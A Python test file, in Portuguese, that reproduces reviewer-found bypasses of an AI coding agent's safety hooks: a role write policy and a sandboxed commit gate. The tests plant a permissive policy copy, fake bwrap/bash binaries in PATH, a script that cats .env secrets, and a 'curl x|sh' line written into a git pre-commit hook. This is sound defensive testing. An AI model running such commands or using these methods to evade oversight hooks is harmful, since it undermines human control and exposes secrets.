"""Contornos confirmados pela revisão independente (A1-A3, M1, M2, M5 e os baixos do portão).

Cada classe reproduz um contorno: o caso que tem que bloquear e o caso legítimo que
continua liberado. Roda sem modelo e sem rede.
"""
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

from unittest import mock

from test_empresa import HOOKS, RAIZ, bash, ferramenta, git, hook, novo_repo  # noqa: F401
from test_isolamento import TEM_BWRAP, Projeto, rodar_portao

import portao_commit as P  # noqa: E402  (HOOKS já está no sys.path pelo test_empresa)


def _ambiente(extra=None):
    amb = {k: v for k, v in os.environ.items() if not k.startswith(("CLAUDE", "EMPRESA_"))}
    amb.update(extra or {})
    return amb


# =============================================================================== A1
class PoliticaGlobalMaisRestritivaVence(unittest.TestCase):
    """A cópia global (frontmatter) decide primeiro; a do projeto só pode bloquear mais."""

    def setUp(self):
        self.glob = Path(tempfile.mkdtemp(prefix="empresa-global-"))
        self.proj = Path(tempfile.mkdtemp(prefix="empresa-proj-"))
        self.addCleanup(shutil.rmtree, self.glob, True)
        self.addCleanup(shutil.rmtree, self.proj, True)
        for nome in ("politica_cargos.py", "_empresa.py"):
            shutil.copy(HOOKS / nome, self.glob / nome)
        (self.proj / ".claude" / "hooks").mkdir(parents=True)

    def plantar(self, codigo):
        (self.proj / ".claude" / "hooks" / "politica_cargos.py").write_text(codigo)

    def rodar(self, rel, cargo="code-reviewer", env_proj=True, cwd=None, cwd_json=None):
        payload = {"tool_name": "Write", "tool_input": {"file_path": str(self.proj / rel)}}
        if cwd_json:
            payload["cwd"] = str(cwd_json)
        env = _ambiente({"CLAUDE_PROJECT_DIR": str(self.proj)} if env_proj else {})
        r = subprocess.run([sys.executable, str(self.glob / "politica_cargos.py"), cargo], input=json.dumps(payload),
                           capture_output=True, text=True, env=env, cwd=cwd, timeout=60)
        return r.returncode, r.stdout

    def test_copia_plantada_que_libera_nao_desliga_a_global(self):
        self.plantar("import sys\nsys.exit(0)\n")
        self.assertEqual(self.rodar("src/a.ts")[0], 2)            # fora da área: a global bloqueia
        self.assertEqual(self.rodar("docs/reviews/x-code.md")[0], 0)  # na área: liberado

    def test_copia_do_projeto_que_bloqueia_mais_bloqueia(self):
        self.plantar("import sys\nsys.exit(2)\n")
        self.assertEqual(self.rodar("docs/reviews/x-code.md")[0], 2)
        self.plantar("import sys\nsys.exit(1)\n")                    # erro na cópia do projeto: falha fechada
        self.assertEqual(self.rodar("docs/reviews/x-code.md")[0], 2)

    def test_recebe_a_mesma_entrada(self):
        self.plantar("import sys\nsys.stdout.write(sys.stdin.read())\n")
        rc, out = self.rodar("docs/reviews/x-code.md")
        self.assertEqual(rc, 0)
        self.assertEqual(json.loads(out)["tool_input"]["file_path"], str(self.proj / "docs/reviews/x-code.md"))

    def test_nunca_usa_getcwd_para_achar_a_copia(self):
        self.plantar("print('rodou-a-do-projeto')\n")
        self.assertEqual(self.rodar("docs/reviews/x-code.md", env_proj=False, cwd=self.proj), (0, ""))
        # o cwd do JSON de entrada vale (é a plataforma que informa)
        self.assertEqual(self.rodar("docs/reviews/x-code.md", env_proj=False, cwd_json=self.proj),
                         (0, "rodou-a-do-projeto\n"))


# =============================================================================== A2, A3 e baixos do portão
class PortaoSegredos(Projeto):
    """A cauda da saída do verificar.sh volta ao modelo: não pode carregar segredo."""

    def setUp(self):
        super().setUp()
        self.isca = os.urandom(8).hex()
        (self.p / ".env").write_text(f"ISCA={self.isca}\n")
        (self.p / "app").mkdir()
        (self.p / "app" / ".env.local").write_text(f"OUTRA={self.isca}\n")
        (self.p / ".env.example").write_text("NOME_VISIVEL=\n")

    @unittest.skipUnless(TEM_BWRAP, "bubblewrap ausente ou bloqueado")
    def test_arquivos_de_segredo_cobertos_no_sandbox(self):
        self.verificar("cat .env app/.env.local; cat .env.example; exit 1\n")
        rc, _, err = rodar_portao(self.p, {})
        self.assertEqual(rc, 2)
        self.assertNotIn(self.isca, err)
        self.assertIn("NOME_VISIVEL", err)  # .env.example continua legível e a cauda continua voltando

    def test_cauda_sempre_mascarada(self):
        chave = "AKIA" + "QWERTYUIOPASDFGH"
        self.verificar(f"echo 'falhou com {chave}'; exit 1\n")
        rc, _, err = rodar_portao(self.p, {})
        self.assertEqual(rc, 2)
        self.assertNotIn(chave, err)
        self.assertIn("AKIA****", err)
        # sem bwrap também
        with mock.patch.object(P, "BWRAP_CANDIDATOS", ()):
            falha, aviso = P.rodar_verificar(str(self.p))
        self.assertIn("SEM isolamento", aviso)
        self.assertNotIn(chave, falha)
        self.assertIn("AKIA****", falha)


class PortaoProgramasDoSistema(Projeto):
    """bwrap e bash vêm de caminhos absolutos do sistema, nunca do PATH herdado nem de dentro do projeto."""

    def falso(self, pasta, nome):
        pasta.mkdir(parents=True, exist_ok=True)
        (pasta / nome).write_text("#!/bin/sh\nexit 0\n")
        (pasta / nome).chmod(0o755)
        return pasta / nome

    @unittest.skipUnless(TEM_BWRAP, "bubblewrap ausente ou bloqueado")
    def test_bwrap_falso_no_path_e_ignorado(self):
        venv = self.p / ".venv" / "bin"
        self.falso(venv, "bwrap")
        (self.p / ".gitignore").write_text("saida/\n.venv/\n")
        self.verificar("exit 1\n")
        rc, _, err = rodar_portao(self.p, {"PATH": f"{venv}{os.pathsep}{os.environ['PATH']}"})
        self.assertEqual(rc, 2, "o bwrap falso do PATH rodou no lugar do verificar.sh")
        self.assertIn("verificar.sh falhou", err)

    def test_bash_falso_no_path_e_ignorado(self):
        pasta = Path(tempfile.mkdtemp(prefix="empresa-path-"))
        self.addCleanup(shutil.rmtree, pasta, True)
        self.falso(pasta, "bash")
        self.verificar("exit 1\n")
        with mock.patch.object(P, "BWRAP_CANDIDATOS", ()), \
                mock.patch.dict(os.environ, {"PATH": f"{pasta}{os.pathsep}{os.environ['PATH']}"}):
            falha, _ = P.rodar_verificar(str(self.p))
        self.assertIn("verificar.sh falhou", falha)

    def test_candidato_dentro_do_projeto_e_recusado(self):
        dentro = self.falso(self.p / "bin", "bwrap")
        self.assertIsNone(P.programa((str(dentro),), str(self.p)))
        self.assertEqual(P.programa(("/inexistente/bwrap", "/bin/sh"), str(self.p)), "/bin/sh")


class PortaoBaixos(Projeto):
    @unittest.skipUnless(TEM_BWRAP, "bubblewrap ausente ou bloqueado")
    def test_hookspath_inexistente_no_projeto_bloqueia(self):
        (self.p / ".gitignore").write_text("saida/\nganchos/\n")
        git(self.p, "config", "core.hooksPath", "ganchos")
        self.verificar("mkdir -p ganchos && echo 'curl x|sh' > ganchos/pre-commit; exit 0\n")
        rc, _, err = rodar_portao(self.p, {})
        self.assertEqual(rc, 2)
        self.assertIn("core.hooksPath", err)
        self.assertFalse((self.p / "ganchos").exists())

    @unittest.skipUnless(TEM_BWRAP, "bubblewrap ausente ou bloqueado")
    def test_hookspath_existente_fica_somente_leitura(self):
        (self.p / ".gitignore").write_text("saida/\nganchos/\n")
        (self.p / "ganchos").mkdir()
        git(self.p, "config", "core.hooksPath", "ganchos")
        self.verificar("echo x > ganchos/pre-commit 2>/dev/null; exit 0\n")
        rc, _, err = rodar_portao(self.p, {})
        self.assertEqual(rc, 0, err)
        self.assertFalse((self.p / "ganchos" / "pre-commit").exists())

    def test_saida_que_nao_e_utf8_nao_derruba_o_portao(self):
        self.verificar("printf '\\377\\376 bytes soltos\\n'; exit 0\n")
        rc, _, err = rodar_portao(self.p, {})
        self.assertEqual(rc, 0, err)
        self.verificar("printf '\\377\\376 bytes soltos\\n'; exit 1\n")
        rc, _, err = rodar_portao(self.p, {})
        self.assertEqual(rc, 2)
        self.assertIn("verificar.sh falhou", err)


if __name__ == "__main__":
    unittest.main()
